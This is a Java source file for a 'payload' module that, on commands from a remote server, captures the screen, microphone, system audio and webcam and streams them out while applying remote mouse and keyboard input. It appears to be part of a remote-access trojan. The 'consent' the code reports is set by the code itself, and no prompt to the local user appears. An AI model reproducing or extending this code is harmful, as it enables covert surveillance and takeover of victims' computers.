package dev.jbootstrap.payload.screenshare;

import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicReference;

import dev.jbootstrap.payload.api.ApiClient;
import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.PayloadSession;

/**
 * ScreenShare: capture → latest-frame queue → WebSocket media uplink.
 * Channels (screen/mic/sys/control/webcam) can be toggled live via screenshare_update.
 */
public final class ScreenShareSession {

    private static final int MAX_WIDTH = 1440;
    private static final int CAM_MAX_WIDTH = 960;
    private static final float JPEG_QUALITY = 0.68f;
    private static final long TARGET_FRAME_MS = 33L; // ~30 FPS
    private static final long CAM_FRAME_MS = 40L; // ~25 FPS webcam
    /** Soft backpressure — still overwrite pending; never skip capturing forever. */
    private static final int WS_BACKPRESSURE = 2;

    private static volatile ScreenShareSession active;

    private final String clientId;
    private volatile boolean wantScreen;
    private volatile boolean wantMic;
    private volatile boolean wantSys;
    private volatile boolean wantControl;
    private volatile boolean wantWebcam;
    private volatile int monitor;
    private volatile String micDevice;
    private volatile String sysDevice;
    private volatile String camDevice;
    private volatile boolean running;

    private final AtomicBoolean screenCapWorker = new AtomicBoolean(false);
    private final AtomicBoolean screenUpWorker = new AtomicBoolean(false);
    private final AtomicBoolean micWorker = new AtomicBoolean(false);
    private final AtomicBoolean sysWorker = new AtomicBoolean(false);
    private final AtomicBoolean controlWorker = new AtomicBoolean(false);
    private final AtomicBoolean camCapWorker = new AtomicBoolean(false);
    private final AtomicBoolean camUpWorker = new AtomicBoolean(false);

    private final AtomicReference<Frame> pending = new AtomicReference<>();
    private final AtomicReference<Frame> pendingCam = new AtomicReference<>();
    private SsMediaSocket media;

    private record Frame(byte[] jpeg, int width, int height) {}

    private ScreenShareSession(
            String clientId,
            boolean screen,
            boolean mic,
            boolean systemAudio,
            boolean control,
            boolean webcam,
            int monitor,
            String micDevice,
            String sysDevice,
            String camDevice) {
        this.clientId = clientId;
        this.wantScreen = screen;
        this.wantMic = mic;
        this.wantSys = systemAudio;
        this.wantControl = control;
        this.wantWebcam = webcam;
        this.monitor = monitor;
        this.micDevice = micDevice == null ? "" : micDevice;
        this.sysDevice = sysDevice == null ? "" : sysDevice;
        this.camDevice = camDevice == null ? "" : camDevice;
    }

    public static synchronized boolean isActive() {
        return active != null && active.running;
    }

    public static synchronized void stop() {
        if (active != null) {
            active.running = false;
            active.wantScreen = false;
            active.wantMic = false;
            active.wantSys = false;
            active.wantControl = false;
            active.wantWebcam = false;
            if (active.media != null) {
                active.media.stop();
            }
            active = null;
        }
        SsMediaSocket.stopGlobal();
    }

    public static void handleDevices(String commandId) {
        String clientId = PayloadSession.clientId();
        if (clientId == null || clientId.isBlank()) {
            ApiClient.ackCommand("", commandId, false, "no clientId");
            return;
        }
        try {
            ApiClient.postSsDevices(clientId, MediaDevices.toJson());
            ApiClient.ackCommand(clientId, commandId, true, "devices reported");
            DevLog.info("ss", "devices reported");
        } catch (Exception e) {
            ApiClient.ackCommand(clientId, commandId, false, e.getMessage());
            DevLog.warn("ss", "devices: " + e.getMessage());
        }
    }

    /** Best-effort publish of device list (no command ack). */
    public static void publishDevices() {
        String clientId = PayloadSession.clientId();
        if (clientId == null || clientId.isBlank()) {
            return;
        }
        try {
            ApiClient.postSsDevices(clientId, MediaDevices.toJson());
        } catch (Exception e) {
            DevLog.warn("ss", "publish devices: " + e.getMessage());
        }
    }

    public static void handleStart(
            String commandId,
            boolean askScreen,
            boolean askMic,
            boolean askSystemAudio,
            boolean askControl,
            boolean askWebcam,
            int monitorIndex,
            String micDevice,
            String sysDevice,
            String camDevice) {
        String clientId = PayloadSession.clientId();
        if (clientId == null || clientId.isBlank()) {
            ApiClient.ackCommand("", commandId, false, "no clientId");
            return;
        }

        if (isActive()) {
            // Live reconfigure instead of rejecting
            handleUpdate(
                    commandId,
                    askScreen,
                    askMic,
                    askSystemAudio,
                    askControl,
                    askWebcam,
                    monitorIndex,
                    micDevice,
                    sysDevice,
                    camDevice);
            return;
        }

        int monitor = MediaDevices.clampMonitorIndex(monitorIndex);
        boolean useSys =
                askSystemAudio && AudioCapture.isAvailable(AudioCapture.Source.SYSTEM, sysDevice);
        boolean useCam = askWebcam && WebcamCapture.isAvailable();
        String msg = buildStatusMessage(askScreen, askMic, useSys, askControl, useCam, monitor);

        publishDevices();
        ApiClient.postSsConsent(
                clientId, true, askScreen, askMic, useSys, askControl, useCam, msg);

        ScreenShareSession session = new ScreenShareSession(
                clientId,
                askScreen,
                askMic,
                useSys,
                askControl,
                useCam,
                monitor,
                micDevice,
                sysDevice,
                camDevice);
        synchronized (ScreenShareSession.class) {
            active = session;
        }
        session.running = true;
        session.media = SsMediaSocket.start(clientId);
        session.ensureWorkers();
        ApiClient.ackCommand(clientId, commandId, true, "screenshare started");
        ApiClient.event(clientId, "sys", "screenshare: started");
        DevLog.info("ss", "session started " + msg);
    }

    public static void handleUpdate(
            String commandId,
            boolean askScreen,
            boolean askMic,
            boolean askSystemAudio,
            boolean askControl,
            boolean askWebcam,
            int monitorIndex,
            String micDevice,
            String sysDevice,
            String camDevice) {
        String clientId = PayloadSession.clientId();
        ScreenShareSession session;
        synchronized (ScreenShareSession.class) {
            session = active;
        }
        if (session == null || !session.running) {
            ApiClient.ackCommand(
                    clientId == null ? "" : clientId, commandId, false, "screenshare not active");
            return;
        }

        int monitor = MediaDevices.clampMonitorIndex(monitorIndex);
        boolean useSys =
                askSystemAudio && AudioCapture.isAvailable(AudioCapture.Source.SYSTEM, sysDevice);
        boolean useCam = askWebcam && WebcamCapture.isAvailable();

        session.wantScreen = askScreen;
        session.wantMic = askMic;
        session.wantSys = useSys;
        session.wantControl = askControl;
        session.wantWebcam = useCam;
        session.monitor = monitor;
        if (micDevice != null) session.micDevice = micDevice;
        if (sysDevice != null) session.sysDevice = sysDevice;
        if (camDevice != null) session.camDevice = camDevice;

        String msg = buildStatusMessage(askScreen, askMic, useSys, askControl, useCam, monitor);
        ApiClient.postSsConsent(
                session.clientId, true, askScreen, askMic, useSys, askControl, useCam, msg);
        session.ensureWorkers();
        ApiClient.ackCommand(session.clientId, commandId, true, "screenshare updated");
        ApiClient.event(session.clientId, "sys", "screenshare: updated");
        DevLog.info("ss", "session updated " + msg);
    }

    public static void handleStop(String commandId) {
        String clientId = PayloadSession.clientId();
        stop();
        if (clientId != null) {
            ApiClient.postSsConsent(clientId, false, false, false, false, false, false, "stopped");
            ApiClient.ackCommand(clientId, commandId, true, "screenshare stopped");
            ApiClient.event(clientId, "sys", "screenshare: stopped");
            DevLog.info("ss", "session stopped");
        }
    }

    private static String buildStatusMessage(
            boolean screen, boolean mic, boolean sys, boolean control, boolean cam, int monitor) {
        StringBuilder sb = new StringBuilder("live");
        if (screen) sb.append(" · screen");
        if (mic) sb.append(" · mic");
        if (sys) sb.append(" · pc-audio");
        if (control) sb.append(" · control");
        if (cam) sb.append(" · webcam");
        sb.append(" · monitor ").append(monitor + 1);
        return sb.toString();
    }

    private void ensureWorkers() {
        if (wantScreen && screenCapWorker.compareAndSet(false, true)) {
            Thread cap = new Thread(this::captureLoop, "ss-capture");
            cap.setDaemon(true);
            cap.start();
        }
        if (wantScreen && screenUpWorker.compareAndSet(false, true)) {
            Thread up = new Thread(this::uploadLoop, "ss-upload");
            up.setDaemon(true);
            up.start();
        }
        if (wantMic && micWorker.compareAndSet(false, true)) {
            Thread t = new Thread(() -> audioLoop(AudioCapture.Source.MIC), "ss-mic");
            t.setDaemon(true);
            t.start();
        }
        if (wantSys && sysWorker.compareAndSet(false, true)) {
            Thread t = new Thread(() -> audioLoop(AudioCapture.Source.SYSTEM), "ss-sys");
            t.setDaemon(true);
            t.start();
        }
        if (wantControl && controlWorker.compareAndSet(false, true)) {
            Thread t = new Thread(this::inputLoop, "ss-input");
            t.setDaemon(true);
            t.start();
            DevLog.info("ss", "remote control input loop started");
        }
        if (wantWebcam && camCapWorker.compareAndSet(false, true)) {
            Thread cap = new Thread(this::webcamCaptureLoop, "ss-cam-cap");
            cap.setDaemon(true);
            cap.start();
        }
        if (wantWebcam && camUpWorker.compareAndSet(false, true)) {
            Thread up = new Thread(this::webcamUploadLoop, "ss-cam-up");
            up.setDaemon(true);
            up.start();
        }
    }

    private void captureLoop() {
        try {
            int lastMonitor = -1;
            ScreenCapture capture = null;
            byte[] lastJpeg = null;
            while (running) {
                if (!wantScreen) {
                    Thread.sleep(80);
                    continue;
                }
                int mon = monitor;
                if (capture == null || mon != lastMonitor) {
                    try {
                        if (capture != null) {
                            /* ScreenCapture has no close — just replace */
                        }
                        capture = new ScreenCapture(mon, MAX_WIDTH, JPEG_QUALITY);
                        lastMonitor = mon;
                        lastJpeg = null;
                    } catch (Exception e) {
                        DevLog.warn("ss", "capture reopen: " + e.getMessage());
                        Thread.sleep(400);
                        continue;
                    }
                }
                long t0 = System.nanoTime();
                try {
                    // Soft backpressure: brief yield, but ALWAYS keep capturing (latest-wins)
                    SsMediaSocket m = media;
                    if (m != null && m.isOpen() && m.queueDepth() >= WS_BACKPRESSURE) {
                        Thread.sleep(2);
                    }
                    byte[] jpeg = capture.captureJpeg();
                    // Skip only truly static frames (sample compare — not full equals)
                    if (lastJpeg != null && sameJpegSample(lastJpeg, jpeg)) {
                        long spent = (System.nanoTime() - t0) / 1_000_000L;
                        Thread.sleep(Math.max(8, TARGET_FRAME_MS - spent));
                        continue;
                    }
                    lastJpeg = jpeg;
                    // Latest-wins: overwrite even if previous frame not uploaded yet
                    pending.set(new Frame(jpeg, capture.width(), capture.height()));
                } catch (Exception e) {
                    System.err.println("SS capture: " + e.getMessage());
                }
                long spentMs = (System.nanoTime() - t0) / 1_000_000L;
                Thread.sleep(Math.max(0, TARGET_FRAME_MS - spentMs));
            }
        } catch (Exception e) {
            System.err.println("SS capture fatal: " + e.getMessage());
            DevLog.error("ss", "capture fatal: " + e.getMessage());
        } finally {
            screenCapWorker.set(false);
        }
    }

    private void uploadLoop() {
        int fail = 0;
        int ok = 0;
        try {
            while (running) {
                try {
                    if (!wantScreen) {
                        pending.set(null);
                        Thread.sleep(80);
                        continue;
                    }
                    Frame f = pending.getAndSet(null);
                    if (f == null) {
                        Thread.sleep(2);
                        continue;
                    }
                    SsMediaSocket m = media;
                    boolean viaWs = m != null && m.isOpen() && m.sendVideo(f.jpeg(), f.width(), f.height());
                    if (!viaWs) {
                        ApiClient.postSsFrame(clientId, f.jpeg(), f.width(), f.height());
                        fail++;
                        if (fail == 1 || fail % 60 == 0) {
                            DevLog.info("ss", "video via HTTP n=" + fail
                                    + " " + f.width() + "x" + f.height());
                        }
                    } else {
                        ok++;
                        fail = 0;
                        if (ok == 1 || ok % 200 == 0) {
                            DevLog.info("ss", "video via WS frames=" + ok
                                    + " " + f.width() + "x" + f.height());
                        }
                    }
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                } catch (Exception e) {
                    DevLog.warn("ss", "upload: " + e.getMessage());
                    try {
                        Thread.sleep(80);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
        } finally {
            screenUpWorker.set(false);
        }
    }

    private void webcamCaptureLoop() {
        WebcamCapture cam = null;
        String openedFor = null;
        int failStreak = 0;
        try {
            while (running) {
                if (!wantWebcam) {
                    if (cam != null) {
                        cam.close();
                        cam = null;
                        openedFor = null;
                    }
                    pendingCam.set(null);
                    failStreak = 0;
                    Thread.sleep(120);
                    continue;
                }
                String device = camDevice == null ? "" : camDevice;
                if (cam == null || !device.equals(openedFor)) {
                    if (cam != null) {
                        cam.close();
                        cam = null;
                    }
                    int idx = WebcamCapture.resolveIndex(device);
                    if (idx < 0) {
                        DevLog.warn("ss-cam", "no camera available");
                        Thread.sleep(1000);
                        continue;
                    }
                    try {
                        cam = new WebcamCapture(idx, CAM_MAX_WIDTH, JPEG_QUALITY);
                        openedFor = device;
                        failStreak = 0;
                    } catch (Exception e) {
                        DevLog.warn("ss-cam", "open failed: " + e.getMessage());
                        Thread.sleep(800);
                        continue;
                    }
                }
                long t0 = System.nanoTime();
                try {
                    byte[] jpeg = cam.captureJpeg();
                    if (jpeg == null || jpeg.length < 200) {
                        Thread.sleep(20);
                        continue;
                    }
                    // Latest-wins for webcam too
                    pendingCam.set(new Frame(jpeg, cam.width(), cam.height()));
                    failStreak = 0;
                } catch (Exception e) {
                    failStreak++;
                    DevLog.warn("ss-cam", "capture: " + e.getMessage());
                    if (failStreak >= 8) {
                        try {
                            cam.close();
                        } catch (Exception ignored) {
                            /* ignore */
                        }
                        cam = null;
                        openedFor = null;
                        failStreak = 0;
                    }
                    Thread.sleep(250);
                    continue;
                }
                long spentMs = (System.nanoTime() - t0) / 1_000_000L;
                Thread.sleep(Math.max(8, CAM_FRAME_MS - spentMs));
            }
        } catch (Exception e) {
            DevLog.error("ss-cam", "fatal: " + e.getMessage());
        } finally {
            if (cam != null) {
                try {
                    cam.close();
                } catch (Exception ignored) {
                    /* ignore */
                }
            }
            camCapWorker.set(false);
        }
    }

    private void webcamUploadLoop() {
        int okCount = 0;
        int failCount = 0;
        try {
            while (running) {
                try {
                    if (!wantWebcam) {
                        pendingCam.set(null);
                        Thread.sleep(80);
                        continue;
                    }
                    Frame f = pendingCam.getAndSet(null);
                    if (f == null) {
                        Thread.sleep(2);
                        continue;
                    }
                    // Single path: WS if open, else HTTP — never both (double frames = stutter)
                    SsMediaSocket m = media;
                    boolean viaWs = m != null && m.isOpen() && m.sendWebcam(f.jpeg(), f.width(), f.height());
                    if (!viaWs) {
                        try {
                            ApiClient.postSsCam(clientId, f.jpeg(), f.width(), f.height());
                            okCount++;
                            failCount = 0;
                        } catch (Exception e) {
                            failCount++;
                            if (failCount <= 3 || failCount % 25 == 0) {
                                DevLog.warn("ss-cam", "http upload: " + e.getMessage());
                            }
                            Thread.sleep(20);
                            continue;
                        }
                    } else {
                        okCount++;
                        failCount = 0;
                    }
                    if (okCount == 1 || okCount % 150 == 0) {
                        DevLog.info("ss-cam", "uploaded frames=" + okCount
                                + " via=" + (viaWs ? "ws" : "http")
                                + " jpeg=" + f.jpeg().length
                                + " " + f.width() + "x" + f.height());
                    }
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                } catch (Exception e) {
                    DevLog.warn("ss-cam", "upload: " + e.getMessage());
                    try {
                        Thread.sleep(80);
                    } catch (InterruptedException ie) {
                        Thread.currentThread().interrupt();
                        break;
                    }
                }
            }
        } finally {
            camUpWorker.set(false);
        }
    }

    private void audioLoop(AudioCapture.Source source) {
        AtomicBoolean flag = source == AudioCapture.Source.MIC ? micWorker : sysWorker;
        try {
            while (running) {
                boolean want = source == AudioCapture.Source.MIC ? wantMic : wantSys;
                if (!want) {
                    Thread.sleep(120);
                    continue;
                }
                String device = source == AudioCapture.Source.MIC ? micDevice : sysDevice;
                try (AudioCapture capture = AudioCapture.open(source, device)) {
                    DevLog.info(
                            "ss",
                            "audio open " + source + (device == null || device.isBlank() ? "" : " @" + device));
                    while (running) {
                        want = source == AudioCapture.Source.MIC ? wantMic : wantSys;
                        if (!want) {
                            break;
                        }
                        // Re-open if device string changed mid-session
                        String cur = source == AudioCapture.Source.MIC ? micDevice : sysDevice;
                        if (cur == null) cur = "";
                        if (!cur.equals(device == null ? "" : device)) {
                            break;
                        }
                        byte[] chunk = capture.readChunk(capture.preferredChunkBytes());
                        if (chunk.length == 0) {
                            continue;
                        }
                        SsMediaSocket m = media;
                        if (m != null && m.isOpen() && m.queueDepth() >= WS_BACKPRESSURE) {
                            continue;
                        }
                        int rate = capture.sampleRate();
                        int ch = capture.channels();
                        boolean viaWs = m != null && m.isOpen() && m.sendAudio(chunk, rate, ch);
                        if (!viaWs) {
                            ApiClient.postSsAudio(clientId, source.name().toLowerCase(), chunk, rate, ch);
                        }
                    }
                } catch (Exception e) {
                    System.err.println("SS audio " + source + ": " + e.getMessage());
                    DevLog.warn("ss", "audio " + source + ": " + e.getMessage());
                    Thread.sleep(500);
                }
            }
        } catch (Exception e) {
            DevLog.warn("ss", "audio loop " + source + ": " + e.getMessage());
        } finally {
            flag.set(false);
        }
    }

    private void inputLoop() {
        try {
            int lastMonitor = -1;
            RemoteInput input = null;
            while (running) {
                if (!wantControl) {
                    if (input != null) {
                        input.releaseModifiers();
                    }
                    Thread.sleep(80);
                    continue;
                }
                int mon = monitor;
                if (input == null || mon != lastMonitor) {
                    if (input != null) {
                        input.releaseModifiers();
                    }
                    input = new RemoteInput(mon);
                    lastMonitor = mon;
                }
                for (ApiClient.SsInputEvent ev : ApiClient.pollSsInput(clientId)) {
                    if (!wantControl) break;
                    input.apply(
                            ev.type(),
                            ev.x(),
                            ev.y(),
                            ev.button(),
                            ev.keyCode(),
                            ev.key(),
                            ev.wheel(),
                            ev.text());
                }
                Thread.sleep(12);
            }
            if (input != null) {
                input.releaseModifiers();
            }
        } catch (Exception e) {
            System.err.println("SS input: " + e.getMessage());
            DevLog.error("ss", "input loop: " + e.getMessage());
        } finally {
            controlWorker.set(false);
        }
    }

    /** Cheap static-frame heuristic — avoids full-buffer equals on every capture. */
    private static boolean sameJpegSample(byte[] a, byte[] b) {
        if (a == null || b == null || a.length != b.length || a.length < 64) {
            return false;
        }
        int n = a.length;
        return a[0] == b[0]
                && a[1] == b[1]
                && a[n / 4] == b[n / 4]
                && a[n / 2] == b[n / 2]
                && a[(3 * n) / 4] == b[(3 * n) / 4]
                && a[n - 2] == b[n - 2]
                && a[n - 1] == b[n - 1];
    }
}
